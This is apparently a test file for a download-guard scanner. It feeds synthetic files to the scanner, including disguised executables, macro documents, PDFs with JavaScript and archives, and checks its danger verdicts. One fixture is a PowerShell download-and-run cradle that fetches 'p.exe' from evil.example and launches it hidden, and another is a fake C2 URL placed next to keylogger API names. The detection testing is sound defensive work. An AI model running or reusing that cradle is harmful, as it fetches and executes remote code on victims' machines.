"""The download guard's analysis on synthetic files. Defender, hash reputation and signatures are injected."""
import io
import os
import zipfile
from pathlib import Path

import pytest

from guardian import filescan

CLEAN = {"found": False, "names": [], "code": 0}
NOREP = {"known_bad": False, "family": None}
NOSIG = {"status": "NotSigned", "signer": ""}
OKSIG = {"status": "Valid", "signer": "CN=Example Software Inc, O=Example, C=US"}


def run(path, name=None, **kw):
    kw.setdefault("defender", lambda p: CLEAN)
    kw.setdefault("reputation", lambda h: NOREP)
    kw.setdefault("signature", lambda p: NOSIG)
    return filescan.analyze(path, name, **kw)


def pe(extra=b""):
    # a minimal "program": MZ header, then whatever strings a real one would carry
    return b"MZ\x90\x00" + b"\x00" * 60 + b"PE\x00\x00" + b"\x00" * 200 + extra


def mp3(extra=b""):
    return b"ID3\x04\x00\x00\x00\x00\x00\x00" + b"\xff\xfb\x90\x00" * 2000 + extra


def test_a_normal_song_is_safe(tmp_path):
    p = tmp_path / "song.mp3"
    p.write_bytes(mp3())
    v = run(p)
    assert v["kind"] == "mp3" and v["verdict"] == "safe" and v["score"] < 40
    assert any(f["what"] == "Media file" for f in v["findings"])


def test_a_program_pretending_to_be_a_song(tmp_path):
    p = tmp_path / "song.mp3"
    p.write_bytes(pe())
    v = run(p)
    assert v["kind"] == "exe" and v["verdict"] == "danger"
    assert any(f["what"] == "Not what it claims" for f in v["findings"])


def test_double_extension_and_hidden_rtl(tmp_path):
    p = tmp_path / "invoice.pdf.exe"
    p.write_bytes(pe())
    assert any(f["what"] == "Double extension" for f in run(p)["findings"])
    q = tmp_path / "photo.exe"
    q.write_bytes(pe())
    v = run(q, name="photo‮gpj.exe")
    assert any(f["what"] == "Disguised name" for f in v["findings"]) and v["verdict"] == "danger"


def test_program_hidden_inside_a_song(tmp_path):
    p = tmp_path / "track.mp3"
    p.write_bytes(mp3(b"\x00" * 5000 + pe()))
    v = run(p)
    assert v["verdict"] == "danger" and any(f["what"] == "Program hidden inside" for f in v["findings"])


def test_unsigned_program_with_spyware_abilities_and_bad_link(tmp_path):
    p = tmp_path / "setup.exe"
    p.write_bytes(pe(b"SetWindowsHookEx\x00GetAsyncKeyState\x00https://fake-bank-login.top/c2\x00http://cdn.example.com/x"))
    bad = lambda h: {"action": "block", "score": 95} if "fake-bank" in h else {"action": "allow", "score": 0}
    v = run(p, site_verdict=bad)
    whats = {f["what"] for f in v["findings"]}
    assert {"Not signed", "Suspicious abilities", "Talks to a known scam address"} <= whats
    assert v["verdict"] == "danger"
    assert "fake-bank-login.top" in v["expected_hosts"] and "example.com" in v["expected_hosts"]   # baseline for the watch


def test_signed_program_is_credited(tmp_path):
    p = tmp_path / "installer.exe"
    p.write_bytes(pe(b"https://updates.example.com/v2"))
    v = run(p, signature=lambda q: OKSIG)
    assert any(f["what"] == "Signed" and "Example Software" in f["detail"] for f in v["findings"])
    assert v["verdict"] == "safe"


def test_zip_with_programs_inside_and_office_macros(tmp_path):
    z = tmp_path / "docs.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("readme.txt", "hi")
        zf.writestr("run_me.exe", pe())
        zf.writestr("inner.zip", b"PK\x03\x04")
    v = run(z)
    whats = {f["what"] for f in v["findings"]}
    assert "Programs inside" in whats and "Archive inside an archive" in whats and v["verdict"] in ("caution", "danger")
    d = tmp_path / "report.docm"
    with zipfile.ZipFile(d, "w") as zf:
        zf.writestr("[Content_Types].xml", "<x/>")
        zf.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0 macro")
    v2 = run(d)
    assert any(f["what"] == "Office macros" for f in v2["findings"]) and v2["verdict"] != "safe"
    c = tmp_path / "clean.docx"
    with zipfile.ZipFile(c, "w") as zf:
        zf.writestr("[Content_Types].xml", "<x/>")
        zf.writestr("word/document.xml", "<w/>")
    assert run(c)["verdict"] == "safe"


def test_script_with_download_cradle(tmp_path):
    p = tmp_path / "fix.ps1"
    p.write_text("$x = Invoke-WebRequest http://evil.example/p.exe; IEX $x; Start-Process -WindowStyle Hidden p.exe")
    v = run(p)
    assert v["verdict"] == "danger" and any(f["what"] == "Downloads and runs code" for f in v["findings"])


def test_pdf_with_javascript(tmp_path):
    p = tmp_path / "statement.pdf"
    p.write_bytes(b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JavaScript (app.alert(1)) >>")
    v = run(p)
    assert any(f["what"] == "Active PDF content" for f in v["findings"]) and v["verdict"] != "safe"
    q = tmp_path / "plain.pdf"
    q.write_bytes(b"%PDF-1.7\n1 0 obj << /Type /Catalog >>")
    assert run(q)["verdict"] == "safe"


def test_defender_and_known_malware_hash_are_decisive(tmp_path):
    p = tmp_path / "photo.png"
    p.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 100)
    assert run(p)["verdict"] == "safe"
    v = run(p, defender=lambda q: {"found": True, "names": ["Trojan:Win32/Test"], "code": 2})
    assert v["verdict"] == "danger" and any(f["what"] == "Antivirus hit" for f in v["findings"])
    v2 = run(p, reputation=lambda h: {"known_bad": True, "family": "AgentTesla"})
    assert v2["verdict"] == "danger" and any(f["what"] == "Known malware" for f in v2["findings"])


def test_origin_host_joins_the_baseline(tmp_path):
    p = tmp_path / "tool.exe"
    p.write_bytes(pe())
    v = run(p, origin_url="https://downloads.vendor.example/tool.exe", signature=lambda q: OKSIG)
    assert "vendor.example" in v["expected_hosts"] or "downloads.vendor.example" in v["expected_hosts"]


@pytest.mark.skipif(os.name != "nt", reason="quarantine uses icacls and alternate data streams")
def test_quarantine_release_and_destroy(tmp_path):
    src = tmp_path / "dl" / "thing.exe"
    src.parent.mkdir()
    src.write_bytes(pe())
    q = filescan.quarantine(src, tmp_path / "q", 7, "https://x.example/thing.exe")
    assert q.exists() and not src.exists() and q.parent.name == "7"
    assert open(str(q) + ":Zone.Identifier").read().startswith("[ZoneTransfer]")
    back = filescan.release(q, src.parent)
    assert back.exists() and back.parent == src.parent and not q.exists()
    q2 = filescan.quarantine(back, tmp_path / "q", 8)
    filescan.destroy(q2)
    assert not q2.exists()
